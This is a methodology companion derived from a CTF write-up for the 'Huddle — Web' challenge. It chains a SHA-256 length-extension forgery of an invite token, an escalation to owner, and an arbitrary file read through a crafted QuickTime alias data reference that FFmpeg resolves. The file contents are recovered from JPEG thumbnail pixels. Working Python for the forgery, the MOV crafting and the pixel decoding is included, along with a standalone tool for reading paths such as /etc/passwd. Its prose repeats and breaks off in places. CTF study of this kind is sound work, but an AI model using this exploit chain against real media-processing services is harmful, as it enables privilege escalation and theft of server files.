# Huddle — Web

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-568BF4055B3782C2`
> Repository: silentzer0/BlackHat-MEA-Quals-2026-Writeups
> Original path: web/huddle-web/README.md
> Source: https://github.com/silentzer0/BlackHat-MEA-Quals-2026-Writeups/blob/5d4a24c41fa92d292ebdf54de5c030b1b0e54f78/web/huddle-web/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

A Slack-like workspace. Three stages: 1. SHA-256 length extension on the invite token appends &role=owner. The MAC is SHA256(secret ‖ message) — a raw prefix hash, so the digest is resumable without knowing the secret. Secret length is brute-forced (it is 12 bytes). 2. Owner unlocks the sink. POST /api/workspace/settings {"video_messages": true} is owner-gated and enables the MOV upload → thumbnail pipeline. 3. Arbitrary file read via MOV external data references. A crafted alis data reference makes FFmpeg treat /flag.txt as the video track's sample data. It renders the file's bytes as 1-bit raw video, and the JPEG thumbnail is handed back to us. Threshold the pixels and repack 8 per byte to

## Concept

A Slack-like workspace. Three stages: 1. SHA-256 length extension on the invite token appends &role=owner. The MAC is SHA256(secret ‖ message) — a raw prefix hash, so the digest is resumable without knowing the secret. Secret length is brute-forced (it is 12 bytes). 2. Owner unlocks the sink. POST /api/workspace/settings {"video_messages": true} is owner-gated and enables the MOV upload → thumbnail pipeline. 3. Arbitrary file read via MOV external data references. A crafted alis data reference makes FFmpeg treat /flag.txt as the video track's sample data. It renders the file's bytes as 1-bit raw video, and the JPEG thumbnail is handed back to us. Threshold the pixels and repack 8 per byte to

## Objective

Reproduce the documented solution for Huddle — Web and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Reproduce
- Reproduce (command 2)
- Stage 1 — length extension on the invite token
- Stage 1 — length extension on the invite token (command 2)

## Tools

curl, python, file

## Phases

### analysis: Reproduce

Gotcha: /api/register takes {"email","password"}. Sending username returns {"error":"email and password required"}. Actual output from the winning run: The file-read primitive is also usable standalone against any path: which prints 32 bytes per line and stops on a full-zero chunk:

```bash
source ~/pwnEnv/bin/activate      # needs Pillow
cd web/huddle-web

# 1. register to get a session cookie
curl -s -i -X POST "$URL/api/register" \
     -H 'Content-Type: application/json' \
     -d '{"email":"pwn7f3a@example.com","password":"Passw0rd!23"}' | grep -i set-cookie
# -> Set-Cookie: sid=247488f30e6df72edbb3639c814a62571254ad4aa386cb34; ...

# 2. run
python3 solve.py "$URL"
```

**Expected:** [*] Original payload: b'team=main&email=pwn7f3a@example.com&role=member'
[+] Owner role obtained with secret length 12: {'ok': True, 'email': '...', 'role': 'owner'}
[+] Video messages enabled
[+] Flag: <REDACTED_FLAG>
...
[0000] b'root:x:0:0:root:/root:/bin/bash\n'
[0020] b'daemon:x:1:1:daemon:/usr/sbin:/us'
...

### analysis: Reproduce (command 2)

Gotcha: /api/register takes {"email","password"}. Sending username returns {"error":"email and password required"}. Actual output from the winning run: The file-read primitive is also usable standalone against any path: which prints 32 bytes per line and stops on a full-zero chunk:

```bash
python3 read_file.py "$URL"  /etc/passwd --limit 2048
```

**Expected:** [*] Original payload: b'team=main&email=pwn7f3a@example.com&role=member'
[+] Owner role obtained with secret length 12: {'ok': True, 'email': '...', 'role': 'owner'}
[+] Video messages enabled
[+] Flag: <REDACTED_FLAG>
...
[0000] b'root:x:0:0:root:/root:/bin/bash\n'
[0020] b'daemon:x:1:1:daemon:/usr/sbin:/us'
...

### analysis: Stage 1 — length extension on the invite token

GET /api/invite returns a base64 token and a hex signature. Decoded, the token is a flat query string: and sig is SHA256(secret ‖ token). That construction is the bug: SHA-256 is a Merkle–Damgård hash with no length hardening, so the published digest is the internal state after the final block. An attacker can load that state and keep hashing. To forge, we need the message the server actually hashed — which includes the padding of the original: solve.py implements the compression function direct

Documented artifact:
team=main&email=pwn7f3a@example.com&role=member

**Expected:** returns a base64 token and a hex signature.

### analysis: Stage 1 — length extension on the invite token (command 2)

GET /api/invite returns a base64 token and a hex signature. Decoded, the token is a flat query string: and sig is SHA256(secret ‖ token). That construction is the bug: SHA-256 is a Merkle–Damgård hash with no length hardening, so the published digest is the internal state after the final block. An attacker can load that state and keep hashing. To forge, we need the message the server actually hashed — which includes the padding of the original: solve.py implements the compression function direct

Documented artifact:
forged = original ‖ glue_padding(secret_len + len(original)) ‖ "&role=owner"

**Expected:** returns a base64 token and a hex signature.

### analysis: Stage 1 — length extension on the invite token (command 3)

GET /api/invite returns a base64 token and a hex signature. Decoded, the token is a flat query string: and sig is SHA256(secret ‖ token). That construction is the bug: SHA-256 is a Merkle–Damgård hash with no length hardening, so the published digest is the internal state after the final block. An attacker can load that state and keep hashing. To forge, we need the message the server actually hashed — which includes the padding of the original: solve.py implements the compression function direct

```python
def extend_sha256(digest_hex, original, suffix, secret_length):
    glue = sha256_padding(secret_length + len(original))
    forged = original + glue + suffix
    processed = secret_length + len(original) + len(glue)
    tail = suffix + sha256_padding(processed + len(suffix))
    state = struct.unpack(">8I", bytes.fromhex(digest_hex))   # resume from the published digest
    for offset in range(0, len(tail), 64):
        state = compress(state, tail[offset:offset + 64])
    return forged, b"".join(struct.pack(">I", v) for v in state).hex()
```

**Expected:** returns a base64 token and a hex signature.

### analysis: Stage 2 — become owner, enable video messages

Owner-gated, and the only thing that opens the MOV upload/thumbnail path. Without it stage 3 has no sink.

```python
api.request("POST", "/api/workspace/settings", {"video_messages": True})
```

### analysis: The primitive

QuickTime/MP4 tracks locate their media through a data reference (dref) inside minf/dinf. Normally it is a self-contained url box — 12 bytes, flags 0x000001 meaning "media is in this same file": That exact byte string is the marker make_dref searches for: Replace it with an alis (Macintosh Alias) box whose flags are 0, i.e. *external*, carrying an absolute path: The 150-byte fixed header is mostly zeros on purpose. make_dref.py documents why: With both level counts zero, FFmpeg's alias parser ta

```python
marker = b"\x00\x00\x00\x0curl \x00\x00\x00\x01"
url_start = data.index(marker)
```

**Expected:** 00 00 00 0c  'url '  00 00 00 01

### analysis: The primitive (command 2)

QuickTime/MP4 tracks locate their media through a data reference (dref) inside minf/dinf. Normally it is a self-contained url box — 12 bytes, flags 0x000001 meaning "media is in this same file": That exact byte string is the marker make_dref searches for: Replace it with an alis (Macintosh Alias) box whose flags are 0, i.e. *external*, carrying an absolute path: The 150-byte fixed header is mostly zeros on purpose. make_dref.py documents why: With both level counts zero, FFmpeg's alias parser ta

```python
fixed = bytearray(150)                                     # alias header; nlvl_from/nlvl_to = 0
path_record = struct.pack(">HH", 2, len(path)) + path      # record type 2 = absolute path
if len(path) & 1:
    path_record += b"\x00"                                 # records are even-aligned
alias_payload = bytes(fixed) + path_record + b"\xff\xff\x00\x00"   # ffff/0000 terminator
alias_box = struct.pack(">I", 12 + len(alias_payload)) + b"alis\x00\x00\x00\x00" + alias_payload
```

**Expected:** 00 00 00 0c  'url '  00 00 00 01

### analysis: The primitive (command 3)

QuickTime/MP4 tracks locate their media through a data reference (dref) inside minf/dinf. Normally it is a self-contained url box — 12 bytes, flags 0x000001 meaning "media is in this same file": That exact byte string is the marker make_dref searches for: Replace it with an alis (Macintosh Alias) box whose flags are 0, i.e. *external*, carrying an absolute path: The 150-byte fixed header is mostly zeros on purpose. make_dref.py documents why: With both level counts zero, FFmpeg's alias parser ta

```python
fixed_alias_record[10] = 0   # volume name length
fixed_alias_record[50] = 0   # target filename length
# nlvl_from/nlvl_to stay zero, selecting the absolute-path branch.
```

**Expected:** 00 00 00 0c  'url '  00 00 00 01

### analysis: Turning it into a byte-range read

The template declares a single sample of 32 bytes (stsz sample_size 0x20, sample_count 1) of raw video. The last patch aims it: stco is the chunk offset table. Normally it points into the file's own mdat; now that the data reference is external, it is an offset into /flag.txt. So stco = N reads bytes N … N+31 of the target. FFmpeg documents this behaviour as a security risk — the MOV demuxer's enable_drefs / use_absolute_path options are off by default precisely because they let a crafted file p

```python
stco_type = data.index(b"stco", url_start + len(alias_box))
set_u32(data, stco_type + 12, file_offset)     # chunk offset = byte offset INTO /flag.txt
```

### analysis: Reading the pixels back

At 32 bytes per sample and 8 pixels unpacked per byte, the frame is 256 one-bit pixels. The thumbnail comes back as JPEG, so decoding is a threshold rather than an exact match: JPEG is lossy, but 1-bit source data is maximally robust to it — a black pixel stays far below 128 and a white one far above, so the midpoint threshold recovers the bits cleanly. Per chunk: build the MOV → POST /api/files/upload (application/octet-stream, expect 201) → POST /api/files/thumbnail {"file_id": …} → GET thumb_

```python
def decode_thumbnail(jpeg):
    image = Image.open(io.BytesIO(jpeg)).convert("L")
    pixels = list(image.tobytes())
    bits = [pixel < 128 for pixel in pixels]
    return bytes(
        sum(int(bits[offset + bit]) << (7 - bit) for bit in range(8))
        for offset in range(0, len(bits), 8)
    )
```

### analysis: Reading the pixels back (command 2)

At 32 bytes per sample and 8 pixels unpacked per byte, the frame is 256 one-bit pixels. The thumbnail comes back as JPEG, so decoding is a threshold rather than an exact match: JPEG is lossy, but 1-bit source data is maximally robust to it — a black pixel stays far below 128 and a white one far above, so the midpoint threshold recovers the bits cleanly. Per chunk: build the MOV → POST /api/files/upload (application/octet-stream, expect 201) → POST /api/files/thumbnail {"file_id": …} → GET thumb_

```python
match = re.search(rb"BHFlagY\{[^}\x00]+\}", recovered)
```

## Source

- Repository: `silentzer0/BlackHat-MEA-Quals-2026-Writeups`
- Path: `web/huddle-web/README.md`
- Commit: `5d4a24c41fa92d292ebdf54de5c030b1b0e54f78`
- URL: https://github.com/silentzer0/BlackHat-MEA-Quals-2026-Writeups/blob/5d4a24c41fa92d292ebdf54de5c030b1b0e54f78/web/huddle-web/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
